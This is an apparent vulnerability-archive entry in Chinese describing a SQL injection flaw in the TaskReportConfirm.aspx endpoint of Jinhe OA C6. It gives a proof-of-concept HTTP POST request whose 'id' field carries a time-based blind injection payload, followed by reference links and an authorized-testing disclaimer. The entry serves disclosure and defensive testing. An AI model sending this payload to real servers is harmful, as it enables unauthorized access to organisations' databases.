---
title: 金和OA-C6 TaskReportConfirm.aspx 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2025-07-10'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9591.html
biupoc_url: https://poc.biu.life/ti/2SXUIBDD0rFbUeE_Mjw-nCtJefgpAA_ADVOsb7FttdEqBLKfOoqg_jCh_iFOHl_zVwNU8gSy2uB4k2pinVLNyx3DhAXHAjopOuwodq-c8kZYwbM
references:
- https://mrxn.net/jswz/jhsoft-TaskReportConfirm-id-sqli.html
- https://www.wlaqsys.com/archives/11809
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://kk12-30.github.io/2025hvv/
- https://mrxn.net/jswz/page/16
---

# 金和OA-C6 TaskReportConfirm.aspx 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2SXUIBDD0rFbUeE_Mjw-nCtJefgpAA_ADVOsb7FttdEqBLKfOoqg_jCh_iFOHl_zVwNU8gSy2uB4k2pinVLNyx3DhAXHAjopOuwodq-c8kZYwbM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2025-07-10
- **PoC 状态**：Public

## 描述

金和OA C6 TaskReportConfirm.aspx 接口处存在SQL注入漏洞，攻击者除了可以利用 SQL 注入漏洞获取数据库中的信息

## PoC

```http
POST /c6/Jhsoft.Web.dailytaskmanage/TaskReportConfirm.aspx/ HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

__EVENTTARGET=xxxx&__EVENTARGUMENT=&__VIEWSTATE=xxxx&txtTaskReportExplain=&chkCallViewer
s=on&hidReportID=0&__VIEWSTATEGENERATOR=xxxxx&id='WAitFor DelaY'0:0:5'&"
```

独立文件：[`pocs/2025/2025_金和oa-c6-taskreportconfirm-aspx-存在sql注入漏洞.http`](../../pocs/2025/2025_金和oa-c6-taskreportconfirm-aspx-存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9591.html
- https://mrxn.net/jswz/jhsoft-TaskReportConfirm-id-sqli.html
- https://www.wlaqsys.com/archives/11809
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://kk12-30.github.io/2025hvv/
- https://mrxn.net/jswz/page/16
